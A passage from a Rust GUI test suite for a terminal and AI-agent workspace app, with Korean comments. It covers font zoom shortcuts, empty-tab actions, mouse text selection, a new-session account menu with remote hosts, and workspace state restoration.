        cx.simulate_keystrokes("cmd-alt-right");
        cx.run_until_parked();
        assert_eq!(
            layout_of(&view, cx).active(),
            expected_tab,
            "expected NavigateForward to reach tab {expected_tab}"
        );
    }
    cx.update(|_, cx| {
        assert!(view.read(cx).can_navigate_back(cx));
        assert!(!view.read(cx).can_navigate_forward(cx));
    });

    std::fs::remove_file(&tmp_file).ok();
}

/// OWE-843: 터미널에 포커스가 있을 때 `⌘-`/`⌘=`/`⌘+`/`⌘0`은 터미널 글꼴 크기만 조절하고
/// 창 전체 UI 배율(`window.rem_size()`)과 에디터 글꼴 크기는 바꾸지 않는다.
#[gpui::test]
fn owe843_terminal_zoom_shortcuts_adjust_only_terminal_font_and_preserve_ui_rem(
    cx: &mut TestAppContext,
) {
    use gpui_component::ActiveTheme as _;
    let path = state_path("owe-843-term-zoom");
    let (_view, cx) = open(cx, path.clone());
    cx.run_until_parked();

    let cell_13 = cx.update(|window, cx| {
        assert_eq!(window.rem_size(), px(16.));
        assert_eq!(
            krill_app_core::settings::terminal_font_pt(cx),
            krill_app_core::settings::DEFAULT_TERMINAL_FONT_SIZE
        );
        assert_eq!(krill_app_core::settings::editor_font_pt(cx), 12);
        assert_eq!(cx.theme().font_size, px(13.));
        assert_eq!(cx.theme().mono_font_size, px(12.));
        krill_app_core::terminal::cell_size(window, cx)
    });

    // ⌘- : 터미널 글꼴만 13 -> 12pt로 감소, UI rem(16px)과 에디터 글꼴(12pt)은 그대로.
    cx.simulate_keystrokes("cmd--");
    cx.run_until_parked();
    cx.update(|window, cx| {
        assert_eq!(window.rem_size(), px(16.));
        assert_eq!(
            krill_app_core::settings::terminal_font_pt(cx),
            krill_app_core::settings::DEFAULT_TERMINAL_FONT_SIZE - 1
        );
        assert_eq!(krill_app_core::settings::editor_font_pt(cx), 12);
        assert_eq!(cx.theme().font_size, px(13.));
        assert_eq!(cx.theme().mono_font_size, px(12.));
        let cell_12 = krill_app_core::terminal::cell_size(window, cx);
        assert!(cell_12.height < cell_13.height);
    });

    // ⌘= 및 ⌘+ : 터미널 글꼴만 12 -> 13 -> 14pt로 증가.
    cx.simulate_keystrokes("cmd-= cmd-+");
    cx.run_until_parked();
    cx.update(|window, cx| {
        assert_eq!(window.rem_size(), px(16.));
        assert_eq!(
            krill_app_core::settings::terminal_font_pt(cx),
            krill_app_core::settings::DEFAULT_TERMINAL_FONT_SIZE + 1
        );
        assert_eq!(krill_app_core::settings::editor_font_pt(cx), 12);
        let cell_14 = krill_app_core::terminal::cell_size(window, cx);
        assert!(cell_14.height > cell_13.height);
    });

    // ⌘0 : 터미널 글꼴만 기본값(13pt)으로 복원.
    cx.simulate_keystrokes("cmd-0");
    cx.run_until_parked();
    cx.update(|window, cx| {
        assert_eq!(window.rem_size(), px(16.));
        assert_eq!(
            krill_app_core::settings::terminal_font_pt(cx),
            krill_app_core::settings::DEFAULT_TERMINAL_FONT_SIZE
        );
        assert_eq!(krill_app_core::settings::editor_font_pt(cx), 12);
    });

    if let Some(dir) = path.parent() {
        std::fs::remove_dir_all(dir).ok();
    }
}

/// OWE-843: 에디터 탭에 포커스가 있을 때 `⌘-`/`⌘=`/`⌘+`/`⌘0`은 에디터 글꼴 크기만 조절하고
/// 창 전체 UI 배율(`window.rem_size()`)과 터미널 글꼴 크기는 바꾸지 않는다.
#[gpui::test]
fn owe843_editor_zoom_shortcuts_adjust_only_editor_font_and_preserve_terminal_and_ui_rem(
    cx: &mut TestAppContext,
) {
    use gpui_component::ActiveTheme as _;
    let path = state_path("owe-843-editor-zoom");
    let (view, cx) = open(cx, path.clone());
    let tmp_file = std::env::temp_dir().join(format!("krill-owe-843-{}.rs", std::process::id()));
    std::fs::write(&tmp_file, "fn main() {\n    println!(\"hello\");\n}\n")
        .expect("write temp file");

    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.open_file(tmp_file.clone(), cx);
        });
    });
    cx.run_until_parked();

    // ⌘- : 에디터 글꼴만 12 -> 11pt로 감소, UI rem(16px)과 터미널 글꼴(13pt)은 그대로.
    cx.simulate_keystrokes("cmd--");
    cx.run_until_parked();
    cx.update(|window, cx| {
        assert_eq!(window.rem_size(), px(16.));
        assert_eq!(krill_app_core::settings::editor_font_pt(cx), 11);
        assert_eq!(
            krill_app_core::settings::terminal_font_pt(cx),
            krill_app_core::settings::DEFAULT_TERMINAL_FONT_SIZE
        );
        assert_eq!(cx.theme().font_size, px(13.));
        assert_eq!(cx.theme().mono_font_size, px(11.));
    });

    // ⌘= 및 ⌘+ : 에디터 글꼴만 11 -> 12 -> 13pt로 증가.
    cx.simulate_keystrokes("cmd-= cmd-+");
    cx.run_until_parked();
    cx.update(|window, cx| {
        assert_eq!(window.rem_size(), px(16.));
        assert_eq!(krill_app_core::settings::editor_font_pt(cx), 13);
        assert_eq!(
            krill_app_core::settings::terminal_font_pt(cx),
            krill_app_core::settings::DEFAULT_TERMINAL_FONT_SIZE
        );
        assert_eq!(cx.theme().mono_font_size, px(13.));
    });

    // ⌘0 : 에디터 글꼴만 기본값(12pt)으로 복원.
    cx.simulate_keystrokes("cmd-0");
    cx.run_until_parked();
    cx.update(|window, cx| {
        assert_eq!(window.rem_size(), px(16.));
        assert_eq!(krill_app_core::settings::editor_font_pt(cx), 12);
        assert_eq!(
            krill_app_core::settings::terminal_font_pt(cx),
            krill_app_core::settings::DEFAULT_TERMINAL_FONT_SIZE
        );
        assert_eq!(cx.theme().mono_font_size, px(12.));
    });

    std::fs::remove_file(&tmp_file).ok();
    if let Some(dir) = path.parent() {
        std::fs::remove_dir_all(dir).ok();
    }
}

/// OWE-869: 탭이 0개인 상태에서 새 에이전트 탭·플로팅 터미널·분할·빈 화면 가이드 버튼을 실행해도 패닉 없이 동작한다.
#[gpui::test]
fn empty_tabs_actions_and_guide_never_panic(cx: &mut TestAppContext) {
    let path = state_path("empty-tabs-actions");
    let (view, cx) = open(cx, path);
    cx.run_until_parked();

    // 마지막 기본 탭 닫기 → 빈 화면 가이드 노출.
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(layout_of(&view, cx).tabs().is_empty());
    assert!(cx.debug_bounds("empty-workspace").is_some());
    assert!(cx.debug_bounds("empty-new-terminal").is_some());
    assert!(cx.debug_bounds("empty-new-agent").is_some());
    assert!(cx.debug_bounds("empty-open-file").is_some());

    // 1. 탭 0개 상태에서 플로팅 터미널 호출 → 패닉 없이 무시.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.float_terminal(krill_proto::SessionId(999), cx);
            assert!(s.layout.tabs().is_empty());
        });
    });

    // 2. 탭 0개 상태에서 new_agent 직접 호출 → 패닉 없이 에이전트 탭 1개 생성.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.new_agent("claude".into(), cx);
        });
    });
    cx.run_until_parked();
    let after_agent = layout_of(&view, cx);
    assert_eq!(after_agent.tabs().len(), 1);
    let pane = after_agent.focused().expect("focused agent pane");
    assert_eq!(
        after_agent.launch(pane).map(|c| &c.program),
        Some(&Program::Agent {
            id: "claude".into()
        })
    );

    // 3. 다시 닫고 ⌘D (SplitRight) → 첫 탭 생성.
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(layout_of(&view, cx).tabs().is_empty());
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);

    // 4. 다시 닫고 ⌘⇧D (SplitDown) → 첫 탭 생성.
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(layout_of(&view, cx).tabs().is_empty());
    cx.simulate_keystrokes("cmd-shift-d");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);

    // 5. 다시 닫고 빈 화면의 '새 터미널' 버튼 클릭 → 첫 탭 생성.
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    let new_term_btn = cx
        .debug_bounds("empty-new-terminal")
        .expect("empty-new-terminal button");
    cx.simulate_click(new_term_btn.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);

    // 6. 다시 닫고 빈 화면의 '새 에이전트' 버튼 클릭 → 첫 탭 생성.
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    let new_agent_btn = cx
        .debug_bounds("empty-new-agent")
        .expect("empty-new-agent button");
    cx.simulate_click(new_agent_btn.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);
}

/// OWE-866: 더블클릭 단어 선택·트리플클릭 줄 선택·Shift+클릭 확장이 동작하고,
#[gpui::test]
fn word_and_line_reverse_and_wrapped_drag_keep_origin_selected(cx: &mut TestAppContext) {
    use krill_proto::screen::{Cell, Flags, Op, Revision, Seq, encode_update};
    use krill_proto::term_modes::{Modes, TERM_MODES};

    let (view, cx) = open(cx, state_path("mouse-word-line-reverse"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(4), ours, cx);
            let modes = Modes {
                kitty: 0,
                flags: Modes::BRACKETED_PASTE,
            };
            let body = postcard::to_stdvec(&modes).unwrap();
            assert!(s.on_frame(pane, TERM_MODES, &body, cx));
            let row = |t: &str| -> Vec<Cell> {
                t.chars()
                    .map(|ch| Cell {
                        ch,
                        ..Cell::default()
                    })
                    .collect()
            };
            let mut wrap0 = row("wrapped012");
            wrap0[9].flags = Flags::WRAPLINE;
            let ops = vec![
                Op::Reset { cols: 10, lines: 4 },
                Op::Line {
                    line: 0,
                    cells: wrap0,
                },
                Op::Line {
                    line: 1,
                    cells: row("tail"),
                },
                Op::Line {
                    line: 2,
                    cells: row("alpha beta"),
                },
                Op::Line {
                    line: 3,
                    cells: row("third line"),
                },
            ];
            let (k, b) =
                ipc::read_frame(&mut &encode_update(Revision(1), Seq(0), ops).unwrap()[0][..])
                    .unwrap()
                    .unwrap();
            assert!(s.on_frame(pane, k, &b, cx));
        });
    });
    cx.run_until_parked();
    let text_of = |view: &Entity<Shell>, cx: &mut VisualTestContext| {
        cx.update(|_, cx| view.read(cx).live[&pane].selection_text.clone())
    };
    let pos_on = |view: &Entity<Shell>, cx: &mut VisualTestContext, col: f32, line: f32| {
        cx.update(|_, cx| {
            let (bounds, cell) = view.read(cx).live[&pane].painted.get();
            point(
                bounds.origin.x + cell.width * (col + 0.5),
                bounds.origin.y + cell.height * (line + 0.5),
            )
        })
    };

    // 더블클릭("beta") 후 앞 단어("alpha")로 역방향 드래그 → 원점 단어 끝까지 유지.
    let start_word = pos_on(&view, cx, 7., 2.);
    let back_word = pos_on(&view, cx, 1., 2.);
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.select_begin(pane, start_word, 2, gpui::Modifiers::default(), cx);
            s.select_move(pane, back_word, cx);
            assert!(s.select_end(pane, cx));
        });
    });
    assert_eq!(text_of(&view, cx).as_deref(), Some("alpha beta"));

    // 트리플클릭("alpha beta", 2행) 후 줄바꿈된 논리 행(0~1행)으로 위쪽 드래그 → 0행 시작부터 2행 끝까지 포함.
    let start_line = pos_on(&view, cx, 2., 2.);
    let up_wrapped = pos_on(&view, cx, 1., 1.);
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.select_begin(pane, start_line, 3, gpui::Modifiers::default(), cx);
            s.select_move(pane, up_wrapped, cx);
            assert!(s.select_end(pane, cx));
        });
    });
    assert_eq!(
        text_of(&view, cx).as_deref(),
        Some("wrapped012tail\nalpha beta")
    );
}

/// 단어·줄 선택은 한 칸짜리라도 클릭 해제에 지워지지 않는다.
#[gpui::test]
fn mouse_double_triple_shift_select(cx: &mut TestAppContext) {
    use krill_proto::screen::{Cell, Op, Revision, Seq, encode_update};
    use krill_proto::term_modes::{Modes, TERM_MODES};

    let (view, cx) = open(cx, state_path("mouse-word-line"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(3), ours, cx);
            let modes = Modes {
                kitty: 0,
                flags: Modes::BRACKETED_PASTE,
            };
            let body = postcard::to_stdvec(&modes).unwrap();
            assert!(s.on_frame(pane, TERM_MODES, &body, cx));
            let row = |t: &str| {
                t.chars()
                    .map(|ch| Cell {
                        ch,
                        ..Cell::default()
                    })
                    .collect()
            };
            let ops = vec![
                Op::Reset { cols: 20, lines: 2 },
                Op::Line {
                    line: 0,
                    cells: row("hello world,foo"),
                },
                Op::Line {
                    line: 1,
                    cells: row("second line"),
                },
            ];
            let (k, b) =
                ipc::read_frame(&mut &encode_update(Revision(1), Seq(0), ops).unwrap()[0][..])
                    .unwrap()
                    .unwrap();
            assert!(s.on_frame(pane, k, &b, cx));
        });
    });
    cx.run_until_parked();
    let text_of = |view: &Entity<Shell>, cx: &mut VisualTestContext| {
        cx.update(|_, cx| view.read(cx).live[&pane].selection_text.clone())
    };

    // 더블클릭 → "world" 단어 선택.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let (bounds, cell) = s.live[&pane].painted.get();
            let pos = |col: f32, line: f32| {
                point(
                    bounds.origin.x + cell.width * (col + 0.5),
                    bounds.origin.y + cell.height * (line + 0.5),
                )
            };
            s.select_begin(pane, pos(7., 0.), 2, gpui::Modifiers::default(), cx);
            assert!(s.select_end(pane, cx));
        });
    });
    assert_eq!(text_of(&view, cx).as_deref(), Some("world"));

    // 더블클릭 후 단어 단위 드래그 확장 → "world,foo".
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let (bounds, cell) = s.live[&pane].painted.get();
            let pos = |col: f32, line: f32| {
                point(
                    bounds.origin.x + cell.width * (col + 0.5),
                    bounds.origin.y + cell.height * (line + 0.5),
                )
            };
            s.select_begin(pane, pos(7., 0.), 2, gpui::Modifiers::default(), cx);
            s.select_move(pane, pos(13., 0.), cx);
            assert!(s.select_end(pane, cx));
        });
    });
    assert_eq!(text_of(&view, cx).as_deref(), Some("world,foo"));

    // 트리플클릭 → 0행 전체.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let (bounds, cell) = s.live[&pane].painted.get();
            let pos = |col: f32, line: f32| {
                point(
                    bounds.origin.x + cell.width * (col + 0.5),
                    bounds.origin.y + cell.height * (line + 0.5),
                )
            };
            s.select_begin(pane, pos(3., 0.), 3, gpui::Modifiers::default(), cx);
            assert!(s.select_end(pane, cx));
        });
    });
    assert_eq!(text_of(&view, cx).as_deref(), Some("hello world,foo"));

    // Shift+클릭 → 기존 anchor 유지, head만 확장.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let (bounds, cell) = s.live[&pane].painted.get();
            let pos = |col: f32, line: f32| {
                point(
                    bounds.origin.x + cell.width * (col + 0.5),
                    bounds.origin.y + cell.height * (line + 0.5),
                )
            };
            s.select_begin(pane, pos(0., 1.), 1, gpui::Modifiers::default(), cx);
            s.select_begin(
                pane,
                pos(5., 1.),
                1,
                gpui::Modifiers {
                    shift: true,
                    ..Default::default()
                },
                cx,
            );
            assert!(s.select_end(pane, cx));
            let sel = s.live[&pane].selection.expect("shift selection");
            assert_eq!(sel.anchor, (1, 0));
            assert_eq!(sel.head, (1, 5));
        });
    });
    assert_eq!(text_of(&view, cx).as_deref(), Some("second"));

    // Alt+drag selects the same column range on every row.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let (bounds, cell) = s.live[&pane].painted.get();
            let pos = |col: f32, line: f32| {
                point(
                    bounds.origin.x + cell.width * (col + 0.5),
                    bounds.origin.y + cell.height * (line + 0.5),
                )
            };
            s.select_begin(
                pane,
                pos(0., 0.),
                1,
                gpui::Modifiers {
                    alt: true,
                    ..Default::default()
                },
                cx,
            );
            s.select_move(pane, pos(4., 1.), cx);
            assert!(s.select_end(pane, cx));
            assert!(s.live[&pane].selection.unwrap().block);
        });
    });
    assert_eq!(text_of(&view, cx).as_deref(), Some("hello\nsecon"));

    // 구분자 더블클릭(한 칸)도 해제에 지워지지 않는다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let (bounds, cell) = s.live[&pane].painted.get();
            let pos = |col: f32, line: f32| {
                point(
                    bounds.origin.x + cell.width * (col + 0.5),
                    bounds.origin.y + cell.height * (line + 0.5),
                )
            };
            s.select_begin(pane, pos(11., 0.), 2, gpui::Modifiers::default(), cx);
            assert!(s.select_end(pane, cx));
            assert!(s.live[&pane].selection.is_some());
        });
    });

    // 움직이지 않은 단일 클릭은 선택을 지운다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let (bounds, cell) = s.live[&pane].painted.get();
            let pos = |col: f32, line: f32| {
                point(
                    bounds.origin.x + cell.width * (col + 0.5),
                    bounds.origin.y + cell.height * (line + 0.5),
                )
            };
            s.select_begin(pane, pos(1., 1.), 1, gpui::Modifiers::default(), cx);
            assert!(s.select_end(pane, cx));
            assert!(s.live[&pane].selection.is_none());
        });
    });
}

/// OWE-879: '+' 새 세션 메뉴는 계정이 1개일 때 하위 메뉴 없이 에이전트 아이콘·단축키(⌥⌘1~4)를 유지하고,
/// 2개 이상일 때만 아이콘이 달린 하위 메뉴를 열며, `new_agent_with_account`도 `launch_host` 원격 타깃과
/// 원격 경로 규칙을 `new_agent`와 동일하게 적용한다.
#[gpui::test]
fn new_session_menu_keeps_shortcut_with_single_account_and_applies_launch_host_for_account_launch(
    cx: &mut TestAppContext,
) {
    use krill_app_core::hosts::HostId;
    use krill_proto::control::{AgentProfile, AgentSettings};
    use krill_proto::usage::{AccountInfo, AccountsSnapshot, ProviderKind, Snapshot};

    let (view, cx) = open(cx, state_path("owe-879"));
    cx.simulate_resize(gpui::size(px(1200.), px(800.)));
    let account = |id: &str, label: &str, active: bool, host_default: bool| AccountInfo {
        id: id.into(),
        provider: ProviderKind::Claude,
        label: label.into(),
        email: None,
        profile_dir: format!("/tmp/{id}"),
        active,
        host_default,
        stale: false,
        usage: Snapshot::default(),
    };
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.link = Link::Up;
            s.agents = Some(AgentSettings {
                permission: Permission::Manual,
                profiles: vec![
                    AgentProfile {
                        id: "claude".into(),
                        name: "Claude Code".into(),
                    },
                    AgentProfile {
                        id: "codex".into(),
                        name: "Codex".into(),
                    },
                ],
            });
            let mut snap = AccountsSnapshot::default();
            snap.advanced.supported = true;
            snap.accounts
                .push(account("claude-default", "Host (.claude)", true, true));
            s.accounts_snapshot = (snap).into();
            cx.notify();
        });
        window.draw(cx).clear(cx);
    });
    cx.run_until_parked();

    // 1. 계정이 1개일 때 '+' 메뉴를 열면 하위 메뉴로 대체되지 않고 ⌥⌘1 단축키가 바로 표시된다.
    // '+' 버튼은 검색 행 호버 때만 보이므로(hover-reveal) 먼저 행 위로 마우스를 올린다.
    // 트리거에 마우스를 둔 채 키보드로 이동해도 첫 두 항목 순서가 유지되는지 확인한다.
    // 참고: 팝업 컨테이너의 "popup-menu" id는 이 gpui 버전의 debug_bounds에 잡히지 않아
    // 메뉴가 열렸음은 항목의 kbd 힌트("kbd:alt-cmd-1" 등)로 확인한다.
    let hover_at = cx
        .debug_bounds("new-session")
        .expect("new-session trigger")
        .center();
    cx.simulate_mouse_move(hover_at, None, gpui::Modifiers::default());
    cx.run_until_parked();
    let trigger = cx.debug_bounds("new-session").expect("new-session trigger");
    cx.simulate_click(trigger.center(), gpui::Modifiers::default());
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("kbd:alt-cmd-1").is_some(),
        "single account must keep ⌥⌘1 shortcut on top-level agent item"
    );
    assert!(cx.debug_bounds("kbd:alt-cmd-2").is_some());
    // 아래 화살표로 Claude Code 항목을 선택해도 불필요한 하위 메뉴가 열리지 않고 Enter로 바로 실행된다.
    cx.simulate_keystrokes("down down enter");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);
    let first_agent_pane = layout_of(&view, cx).active_tab().focused;
    assert_eq!(
        layout_of(&view, cx)
            .launch(first_agent_pane)
            .map(|c| (&c.program, &c.account)),
        Some((
            &Program::Agent {
                id: "claude".into()
            },
            &None
        ))
    );

    // 2. 원격 실행 위치를 선택한 상태에서 `new_agent_with_account`를 호출하면 원격 호스트와 원격 경로 규칙이 적용된다.
    let remote_host = HostId::Remote("studio-mac".into());
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.set_launch_host(remote_host.clone(), cx);
            s.new_agent_with_account("claude".into(), "claude-work".into(), cx);
        });
    });
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 3);
    let remote_pane_1 = layout_of(&view, cx).active_tab().focused;
    assert_eq!(
        layout_of(&view, cx).host(remote_pane_1),
        &remote_host,
        "new_agent_with_account must apply self.launch_host to the new pane"
    );
    let layout_1 = layout_of(&view, cx);
    let launch_1 = layout_1.launch(remote_pane_1).expect("remote launch");
    assert_eq!(
        launch_1.program,
        Program::Agent {
            id: "claude".into()
        }
    );
    assert_eq!(launch_1.account.as_deref(), Some("claude-work"));
    assert!(
        launch_1.cwd.is_empty(),
        "switching from local pane to remote launch_host must use remote default cwd (empty)"
    );

    // 이미 같은 원격 호스트 패인에 포커스되어 있을 때는 그 원격 폴더 경로를 그대로 이어받는다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let mut updated = s.launch_for(remote_pane_1);
            updated.cwd = b"/home/owen/remote-work".to_vec();
            s.layout.set_launch(remote_pane_1, updated);
            s.new_agent_with_account("claude".into(), "claude-work".into(), cx);
        });
    });
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 4);
    let remote_pane_2 = layout_of(&view, cx).active_tab().focused;
    assert_eq!(layout_of(&view, cx).host(remote_pane_2), &remote_host);
    let layout_2 = layout_of(&view, cx);
    let launch_2 = layout_2
        .launch(remote_pane_2)
        .expect("second remote launch");
    assert_eq!(launch_2.account.as_deref(), Some("claude-work"));
    assert_eq!(launch_2.cwd, b"/home/owen/remote-work".to_vec());
}

/// OWE-842: 앱 재시작(시나리오 A) 및 PC 재부팅/콜드 세션 자동 재개(시나리오 B) 시 8대 워크스페이스 상태가
/// 빠짐없이 저장·복원되는지 검증한다.
#[gpui::test]
fn owe_842_full_workspace_restoration_scenarios_a_and_b(cx: &mut TestAppContext) {
    use std::os::unix::net::UnixStream;
    use std::sync::Arc;

    use krill_app_core::diff::PanelTab;
    use krill_app_core::hosts::HostId;
    use krill_app_core::layout::{SavedFileState, SavedWindowBounds, SavedWindowMode, TabColor};
    use krill_app_core::sidebar::options::GroupKey;
    use krill_proto::SessionId;
    use krill_proto::control::{AgentState, AgentStatus, Cold};
    use krill_proto::screen::{Cell, Op, Revision, Seq, encode_update};

    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }

    // 1. 창 크기·위치·전체화면/최대화 모드 변환 및 디스크 사전 조회(peek_window_bounds) 검증
    let bounds_full = SavedWindowBounds {
        x: 140.0,
        y: 90.0,
        width: 1520.0,
        height: 940.0,
        mode: SavedWindowMode::Fullscreen,
    };
    let gpui_bounds = gpui_window_bounds_from_saved(bounds_full);
    assert_eq!(saved_window_bounds_from_gpui(gpui_bounds), bounds_full);

    let path = state_path("owe-842-e2e");
    let tmp_file = std::env::temp_dir().join(format!("krill-owe-842-{}.md", std::process::id()));
    std::fs::write(&tmp_file, "# line 1\nline 2\nline 3\nline 4\n").expect("write temp md");

    let (view, cx) = open(cx, path.clone());
    let wt_a = PathBuf::from("/repo/a");
    let wt_b = PathBuf::from("/repo/b");
    let remote_host = HostId::Remote("remote-dev".into());
    let group_key =
        GroupKey::WorkspaceStatus(krill_proto::orchestration::WorkspaceStatus::InReview);

    let snapshot = sidebar::Snapshot {
        sessions: vec![sidebar::Session {
            id: SessionId(101),
            status: AgentStatus {
                state: AgentState::Working,
                agent: "claude".into(),
                ..AgentStatus::UNKNOWN
            },
            worktree: Some(wt_b.clone()),
            cwd: Some(wt_b.clone()),
            account: None,
        }],
        trees: [(PathBuf::from("/repo"), vec![wt_a.clone(), wt_b.clone()])].into(),
    };
    cx.update(|_, cx| {
        let sidebar = view.read(cx).sidebar.clone();
        sidebar.update(cx, |sb, cx| {
            sb.connect_source(Arc::new(Memory(snapshot)), cx);
        });
    });
    cx.run_until_parked();

    // 2~8. 복합 상태 구성:
    // - 탭 0: 좌우 분할 2칸(비율 0.35), 첫 칸 SessionId(101), 둘째 칸 SessionId(102), 탭 핀 고정 + Green 색상
    // - 탭 1: 파일 에디터 탭(3행 4열 커서, 편집 모드 preview=false)
    // - 탭 2: 원격 호스트 탭(remote-dev)
    // - 사이드바: 접힘(collapsed=true), 너비 275px, 워크트리 `/repo/b` 선택, `/repo/a` 접힘, PR 그룹/호스트 접힘
    // - 우측 패널: 열림(panel_collapsed=false), `PanelTab::Search` 활성, 너비 340px
    let (pane_0a, pane_0b, file_pane) = cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            assert!(s.layout.set_window_bounds(bounds_full));
            let p0a = s.layout.focused().expect("initial pane");
            s.layout.set_session(p0a, SessionId(101));
            s.layout.set_launch(
                p0a,
                Create {
                    account: None,
                    program: Program::Login,
                    cwd: b"/repo/old-cwd".to_vec(),
                    cols: 80,
                    rows: 24,
                },
            );
            s.layout.split(Axis::Horizontal);
            let p0b = s.layout.focused().expect("split pane");
            s.layout.set_session(p0b, SessionId(102));
            s.layout.set_ratio(&[], 0.35);
            s.layout.toggle_pin_tab(0);
            s.layout.set_tab_color(0, Some(TabColor::Green));

            // 라이브 세션의 최신 cwd는 재스폰용 별도 보관에 동기화되고(시나리오 B 대비),
            // 폴더(launches·folder()·Open in 기준)는 그대로 유지되는지 확인
            s.sidebar.update(cx, |sb, cx| {
                sb.fold(&wt_a, Some(false), cx);
                sb.fold_group(group_key, Some(false), cx);
                sb.fold_host(&remote_host, Some(false), cx);
                sb.toggle_card_sessions(&wt_b, cx);
                sb.select_worktree(Some(wt_b.clone()), cx);
            });
            let sb_snap = s.sidebar.read(cx);
            assert!(s.sync_live_cwds(sb_snap).is_empty());
            // 폴더는 설정된 cwd 그대로(워크트리 루트 유지), 최신 라이브 cwd는 재스폰 보관으로 분리.
            assert_eq!(
                s.layout.launch(p0a).map(|l| l.cwd.as_slice()),
                Some(&b"/repo/old-cwd"[..])
            );
            assert_eq!(s.layout.respawn_cwd(p0a), Some(&b"/repo/b"[..]));
            // 사이드바에 없는 세션(102)의 칸은 재스폰 보관에 손대지 않는다.
            assert_eq!(s.layout.respawn_cwd(p0b), None);

            // 파일 에디터 탭 열기(1-based 커서 4행 5열 -> 0-based line=3, column=4)
            s.open_file_at(tmp_file.clone(), 4, 5, cx);
            let fp = s.layout.focused().expect("file pane");
            (p0a, p0b, fp)
        })
    });
    cx.run_until_parked();
    // apply_goto가 다음 프레임에 커서를 옮기도록 한 번 더 갱신한 뒤 편집 모드(preview=false)로 전환
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.set_preview(file_pane, false, window, cx);
        });
    });
    cx.run_until_parked();

    let remote_pane = cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            // 원격 호스트 탭 열기
            s.new_folder_tab_on(
                remote_host.clone(),
                std::path::Path::new("/home/dev/app"),
                Program::Login,
                cx,
            );
            let rp = s.layout.focused().expect("remote pane");

            // 탭 0의 둘째 칸(p0b)을 활성 포커스로 두고 사이드바/우측 패널 상태 설정
            s.layout.activate(0);
            s.layout.focus(pane_0b);
            s.layout.sidebar_width = 275.0;
            s.layout.panel_width = 340.0;
            s.toggle_sidebar(cx); // sidebar_collapsed = true
            s.toggle_workspace_search(window, cx); // panel_collapsed = false, panel_tab = Search
            s.save();
            rp
        })
    });
    cx.run_until_parked();
    cx.update(|_, cx| view.read(cx).flush_layout());

    assert_eq!(Layout::peek_window_bounds(&path), Some(bounds_full));

    // === 시나리오 A: 앱을 닫았다가 다시 켰을 때(새 Shell 생성) 8대 항목 복원 검증 ===
    let (restored, cx) = cx.add_window_view(|_, cx| Shell::new(Some(path.clone()), cx));
    cx.run_until_parked();
    cx.update(|_, cx| {
        let s = restored.read(cx);
        // (1) 창 크기·위치·모드
        assert_eq!(s.layout.window_bounds(), Some(bounds_full));
        // (2) 사이드바 접힘·너비·선택된 워크트리·접힌 워크트리/그룹/호스트
        assert!(s.layout.sidebar_collapsed);
        assert!(!s.sidebar.read(cx).is_visible());
        assert!((s.layout.sidebar_width - 275.0).abs() < f32::EPSILON);
        let sb = s.sidebar.read(cx);
        assert!(sb.is_collapsed(&wt_a));
        assert!(sb.is_group_collapsed(group_key));
        assert!(sb.is_host_collapsed(&remote_host));
        assert!(sb.is_card_expanded(&wt_b));
        assert_eq!(
            sb.selected_worktree().map(std::path::Path::to_path_buf),
            Some(wt_b.clone())
        );
        // (3) 탭 순서·핀·색상·활성 탭
        assert_eq!(s.layout.tabs().len(), 3);
        assert_eq!(s.layout.active(), 0);
        assert!(s.layout.is_tab_pinned(0));
        assert_eq!(s.layout.tab_color(0), Some(TabColor::Green));
        // (4) 분할 구조·비율·포커스된 분할 칸
        assert_eq!(s.layout.focused(), Some(pane_0b));
        let PaneTree::Split {
            axis,
            ratio,
            first,
            second,
        } = &s.layout.tabs()[0].root
        else {
            panic!("tab 0 root must be split");
        };
        assert_eq!(*axis, Axis::Horizontal);
        assert!((ratio - 0.35).abs() < 1e-5);
        assert_eq!(**first, PaneTree::Leaf(pane_0a));
        assert_eq!(**second, PaneTree::Leaf(pane_0b));
        // (5-A) 터미널 세션 ID 보존. 폴더(launches)는 설정된 cwd 그대로 유지되고,
